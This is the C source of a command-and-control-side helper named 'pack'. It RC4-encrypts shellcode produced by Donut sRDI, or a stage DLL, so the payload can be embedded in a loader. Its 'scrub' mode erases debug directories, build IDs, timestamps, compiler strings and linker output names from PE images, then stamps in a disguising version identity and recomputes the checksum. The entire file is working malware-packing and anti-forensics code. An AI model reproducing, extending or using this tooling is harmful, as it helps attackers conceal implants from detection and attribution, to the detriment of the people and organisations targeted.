/*
 * pack - C2-side helper that RC4-encrypts a shellcode blob for embedding.
 *
 * Usage:
 *   pack <in.bin> <payload.bin> <key.bin> [key-hex]
 *   pack scrub <image>
 *
 *   scrub clears the debug data-directory entry left by the host linker, then
 *   writes a real build epoch, a VERSIONINFO/asInvoker-manifest resource tree,
 *   and the final PE checksum, without changing the mapped image.
 *
 *   in.bin       Donut sRDI shellcode (or stage DLL) to embed
 *   payload.bin  output: RC4-encrypted blob
 *   key.bin      output: raw RC4 key bytes
 *   key-hex      optional 1..256-byte key as hex; a fresh random 16-byte key
 *                is generated when omitted
 *
 * The pair is embedded by build.sh's stage_data.S (.incbin), not as an
 * RCDATA resource, so the DLL host works when mapped in memory.
 *
 * Compiled with the host C compiler by build.sh, so it runs natively on the
 * C2 (Linux) or on Windows (msys2). The random key source is /dev/urandom on
 * POSIX and RtlGenRandom (SystemFunction036, advapi32) on Windows.
 */
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "pe_identity.h"
#include "util/rc4.h"

#ifdef _WIN32
#include <windows.h>

/* RtlGenRandom is not declared in the mingw headers; resolve it at runtime
 * so the helper needs no extra import library. */
typedef BOOLEAN(WINAPI *rtl_gen_random_fn)(PVOID, ULONG);

static int random_bytes(unsigned char *buf, size_t len) {
  static rtl_gen_random_fn fn = NULL;
  size_t off = 0;

  if (fn == NULL) {
    HMODULE advapi = LoadLibraryA("advapi32.dll");
    if (advapi == NULL) {
      return -1;
    }
    fn = (rtl_gen_random_fn)(void *)GetProcAddress(advapi, "SystemFunction036");
    if (fn == NULL) {
      return -1;
    }
  }
  while (off < len) {
    ULONG chunk = (ULONG)((len - off) > 0x4000 ? 0x4000 : (len - off));
    if (!fn(buf + off, chunk)) {
      return -1;
    }
    off += chunk;
  }
  return 0;
}
#else /* POSIX */
#include <fcntl.h>
#include <unistd.h>

static int random_bytes(unsigned char *buf, size_t len) {
  int fd = open("/dev/urandom", O_RDONLY);
  size_t off = 0;

  if (fd < 0) {
    return -1;
  }
  while (off < len) {
    ssize_t n = read(fd, buf + off, len - off);
    if (n <= 0) {
      close(fd);
      return -1;
    }
    off += (size_t)n;
  }
  close(fd);
  return 0;
}
#endif

static int hex_val(char c) {
  if (c >= '0' && c <= '9') {
    return c - '0';
  }
  if (c >= 'a' && c <= 'f') {
    return c - 'a' + 10;
  }
  if (c >= 'A' && c <= 'F') {
    return c - 'A' + 10;
  }
  return -1;
}

/* hex_decode decodes hex into key; returns decoded length or -1. */
static int hex_decode(const char *hex, unsigned char *key, size_t key_cap) {
  size_t n = strlen(hex);
  size_t i;

  if (n == 0 || n % 2 != 0 || n / 2 > key_cap) {
    return -1;
  }
  for (i = 0; i < n / 2; i++) {
    int hi = hex_val(hex[i * 2]);
    int lo = hex_val(hex[i * 2 + 1]);
    if (hi < 0 || lo < 0) {
      return -1;
    }
    key[i] = (unsigned char)((hi << 4) | lo);
  }
  return (int)(n / 2);
}

static void usage(const char *prog) {
  fprintf(stderr,
          "usage: %s <in.bin> <payload.bin> <key.bin> [key-hex]\n"
          "       %s scrub <image>\n"
          "  RC4-encrypt <in.bin> into <payload.bin>; write the RC4 key\n"
          "  (from [key-hex], or a random 16-byte key) to <key.bin>\n",
          prog, prog);
}

static int zero_literal(FILE *f, long file_size, const char *literal);
static int pe_set_checksum(FILE *f, long file_size, long opt_off);

/* scrub_pe clears the COFF timestamp and IMAGE_DIRECTORY_ENTRY_DEBUG. The
 * host linker emits both for optimized links; neither is needed at runtime. */
static int scrub_pe(const char *path) {
  FILE *f;
  unsigned char dos[0x40];
  unsigned char coff[8];
  unsigned char opt[2];
  long pe_off;
  long opt_off;
  long data_dir;
  long file_size;
  unsigned char zero[8] = {0};

  f = fopen(path, "r+b");
  if (f == NULL) {
    return -1;
  }
  if (fseek(f, 0, SEEK_END) != 0 || (file_size = ftell(f)) < 0x40 ||
      fseek(f, 0, SEEK_SET) != 0 ||
      fread(dos, 1, sizeof(dos), f) != sizeof(dos) || dos[0] != 'M' ||
      dos[1] != 'Z') {
    fclose(f);
    return -1;
  }
  pe_off = (long)((uint32_t)dos[0x3c] | ((uint32_t)dos[0x3d] << 8) |
                  ((uint32_t)dos[0x3e] << 16) | ((uint32_t)dos[0x3f] << 24));
  if (pe_off <= 0 || pe_off > file_size - 24 ||
      fseek(f, pe_off, SEEK_SET) != 0 ||
      fread(coff, 1, sizeof(coff), f) != sizeof(coff) || coff[0] != 'P' ||
      coff[1] != 'E' || coff[2] != 0 || coff[3] != 0) {
    fclose(f);
    return -1;
  }
  opt_off = pe_off + 24;
  if (fseek(f, opt_off, SEEK_SET) != 0 ||
      fread(opt, 1, sizeof(opt), f) != sizeof(opt)) {
    fclose(f);
    return -1;
  }
  if (opt[0] == 0x0b && opt[1] == 0x01) { /* PE32: 0x10b */
    data_dir = opt_off + 96;
  } else if (opt[0] == 0x0b && opt[1] == 0x02) { /* PE32+: 0x20b */
    data_dir = opt_off + 112;
  } else {
    fclose(f);
    return -1;
  }
  /* IMAGE_DIRECTORY_ENTRY_DEBUG is data-directory entry 6. */
  if (data_dir + 6 * 8 + 8 > file_size ||
      fseek(f, data_dir + 6 * 8, SEEK_SET) != 0 ||
      fwrite(zero, 1, sizeof(zero), f) != sizeof(zero)) {
    fclose(f);
    return -1;
  }

  /* Neutralize compiler-identification sections. The PE loader ignores a
   * section whose size is zero; clearing its name and data removes the
   * build-id bytes without rewriting the rest of the image (objcopy's PE
   * section removal produces images Windows refuses to start). */
  {
    unsigned char coff_full[20];
    unsigned char sec[40];
    uint16_t nsections;
    uint16_t opt_size;
    long sec_off;
    uint16_t i;

    if (fseek(f, pe_off + 4, SEEK_SET) != 0 ||
        fread(coff_full, 1, sizeof(coff_full), f) != sizeof(coff_full)) {
      fclose(f);
      return -1;
    }
    nsections = (uint16_t)(coff_full[2] | (coff_full[3] << 8));
    opt_size = (uint16_t)(coff_full[16] | (coff_full[17] << 8));
    sec_off = opt_off + (long)opt_size;
    for (i = 0; i < nsections; i++) {
      long this_off = sec_off + (long)i * 40;
      uint32_t raw_ptr;
      uint32_t raw_size;
      int drop = 0;

      if (fseek(f, this_off, SEEK_SET) != 0 ||
          fread(sec, 1, sizeof(sec), f) != sizeof(sec)) {
        fclose(f);
        return -1;
      }
      if (memcmp(sec, ".buildid", 8) == 0 || memcmp(sec, ".comment", 8) == 0) {
        drop = 1;
      }
      if (!drop) {
        continue;
      }
      raw_ptr = (uint32_t)sec[20] | ((uint32_t)sec[21] << 8) |
                ((uint32_t)sec[22] << 16) | ((uint32_t)sec[23] << 24);
      raw_size = (uint32_t)sec[16] | ((uint32_t)sec[17] << 8) |
                 ((uint32_t)sec[18] << 16) | ((uint32_t)sec[19] << 24);
      if (raw_size != 0 && raw_ptr <= (uint32_t)file_size &&
          raw_size <= (uint32_t)file_size - raw_ptr) {
        unsigned char chunk[512] = {0};
        uint32_t left = raw_size;
        if (fseek(f, raw_ptr, SEEK_SET) != 0) {
          fclose(f);
          return -1;
        }
        while (left != 0) {
          uint32_t n = left < sizeof(chunk) ? left : (uint32_t)sizeof(chunk);
          if (fwrite(chunk, 1, n, f) != n) {
            fclose(f);
            return -1;
          }
          left -= n;
        }
      }
      /* Rename the now-empty section to a standard read-only name. Zeroing
       * its geometry makes Windows reject the image, so it keeps its
       * original RVA and size. */
      memset(sec, 0, 8);
      memcpy(sec, ".rdata", 6);
      if (fseek(f, this_off, SEEK_SET) != 0 || fwrite(sec, 1, 8, f) != 8) {
        fclose(f);
        return -1;
      }
    }
  }

  /* Timestamp and a stale checksum are both build metadata. */
  if (fseek(f, pe_off + 8, SEEK_SET) != 0 || fwrite(zero, 1, 4, f) != 4 ||
      fseek(f, opt_off + 64, SEEK_SET) != 0 || fwrite(zero, 1, 4, f) != 4) {
    fclose(f);
    return -1;
  }
  if (zero_literal(f, file_size, "loader_out.dll") != 0 ||
      zero_literal(f, file_size, "loader_out.exe") != 0 ||
      zero_literal(f, file_size, "Mingw-w64 runtime failure:") != 0 ||
      pe_set_checksum(f, file_size, opt_off) != 0) {
    fclose(f);
    return -1;
  }
  fclose(f);
  return 0;
}

/* pe_set_checksum writes the standard PE checksum after all scrub changes. */
static int pe_set_checksum(FILE *f, long file_size, long opt_off) {
  unsigned char *buf;
  size_t size;
  size_t i;
  uint64_t sum = 0;
  uint32_t checksum;

  if (file_size <= 0) {
    return 0;
  }
  size = (size_t)file_size;
  buf = malloc(size);
  if (buf == NULL) {
    return -1;
  }
  if (fseek(f, 0, SEEK_SET) != 0 || fread(buf, 1, size, f) != size) {
    free(buf);
    return -1;
  }
  for (i = 0; i + 1 < size; i += 2) {
    uint32_t word = (uint32_t)buf[i] | ((uint32_t)buf[i + 1] << 8);
    sum += word;
    sum = (sum & 0xffffu) + (sum >> 16);
  }
  if (i < size) {
    sum += buf[i];
  }
  sum = (sum & 0xffffu) + (sum >> 16);
  sum = (sum & 0xffffu) + (sum >> 16);
  checksum = (uint32_t)(sum + (uint64_t)size);
  free(buf);
  if (fseek(f, opt_off + 64, SEEK_SET) != 0 ||
      fwrite(&checksum, 1, 4, f) != 4) {
    return -1;
  }
  return 0;
}

/* zero_literal clears every occurrence of a build-time literal in one pass.
 * The host linker embeds its scratch output name and the MinGW CRT embeds its
 * fatal-error banner; neither is useful in a released image. */
static int zero_literal(FILE *f, long file_size, const char *literal) {
  unsigned char *buf;
  size_t lit_len = strlen(literal);
  size_t size;
  size_t i;
  int changed = 0;

  if (lit_len == 0 || file_size <= 0) {
    return 0;
  }
  size = (size_t)file_size;
  buf = malloc(size);
  if (buf == NULL) {
    return -1;
  }
  if (fseek(f, 0, SEEK_SET) != 0 || fread(buf, 1, size, f) != size) {
    free(buf);
    return -1;
  }
  for (i = 0; i + lit_len <= size; i++) {
    if (memcmp(buf + i, literal, lit_len) == 0) {
      memset(buf + i, 0, lit_len);
      changed = 1;
    }
  }
  if (changed &&
      (fseek(f, 0, SEEK_SET) != 0 || fwrite(buf, 1, size, f) != size)) {
    free(buf);
    return -1;
  }
  free(buf);
  return 0;
}

static int read_file(const char *path, unsigned char **buf, size_t *len) {
  FILE *f = fopen(path, "rb");
  long size;

  if (f == NULL) {
    fprintf(stderr, "pack: cannot open %s\n", path);
    return -1;
  }
  if (fseek(f, 0, SEEK_END) != 0 || (size = ftell(f)) < 0 ||
      fseek(f, 0, SEEK_SET) != 0) {
    fprintf(stderr, "pack: cannot size %s\n", path);
    fclose(f);
    return -1;
  }
  *buf = malloc((size_t)size ? (size_t)size : 1);
  if (*buf == NULL) {
    fprintf(stderr, "pack: out of memory\n");
    fclose(f);
    return -1;
  }
  if (size > 0 && fread(*buf, 1, (size_t)size, f) != (size_t)size) {
    fprintf(stderr, "pack: short read on %s\n", path);
    free(*buf);
    *buf = NULL;
    fclose(f);
    return -1;
  }
  fclose(f);
  *len = (size_t)size;
  return 0;
}

static int write_file(const char *path, const unsigned char *buf, size_t len) {
  FILE *f = fopen(path, "wb");

  if (f == NULL) {
    fprintf(stderr, "pack: cannot write %s\n", path);
    return -1;
  }
  if (len > 0 && fwrite(buf, 1, len, f) != len) {
    fprintf(stderr, "pack: short write on %s\n", path);
    fclose(f);
    return -1;
  }
  fclose(f);
  return 0;
}

int main(int argc, char **argv) {
  unsigned char *plain = NULL;
  unsigned char *key = NULL;
  size_t plain_len = 0;
  int key_len = 0;
  rc4_ctx ctx;

  if (argc == 3 && strcmp(argv[1], "scrub") == 0) {
    if (scrub_pe(argv[2]) != 0 || pe_identity_apply(argv[2]) != 0) {
      return 1;
    }
    return 0;
  }
  if (argc != 4 && argc != 5) {
    usage(argv[0]);
    return 2;
  }

  if (read_file(argv[1], &plain, &plain_len) != 0) {
    return 1;
  }
  if (plain_len == 0) {
    fprintf(stderr, "pack: input %s is empty\n", argv[1]);
    free(plain);
    return 1;
  }

  key = malloc(256);
  if (key == NULL) {
    fprintf(stderr, "pack: out of memory\n");
    free(plain);
    return 1;
  }
  if (argc == 5 && argv[4][0] != '\0') {
    key_len = hex_decode(argv[4], key, 256);
    if (key_len <= 0) {
      fprintf(stderr, "pack: invalid key hex (need 1..256 bytes, even-length "
                      "hex digits)\n");
      free(plain);
      free(key);
      return 1;
    }
  } else {
    if (random_bytes(key, 16) != 0) {
      fprintf(stderr, "pack: cannot generate a random key\n");
      free(plain);
      free(key);
      return 1;
    }
    key_len = 16;
  }

  rc4_init(&ctx, key, (size_t)key_len);
  rc4_crypt(&ctx, plain, plain_len);

  if (write_file(argv[2], plain, plain_len) != 0 ||
      write_file(argv[3], key, (size_t)key_len) != 0) {
    free(plain);
    free(key);
    return 1;
  }

  fprintf(stderr, "pack: %zu bytes encrypted with a %d-byte RC4 key\n",
          plain_len, key_len);
  free(plain);
  free(key);
  return 0;
}
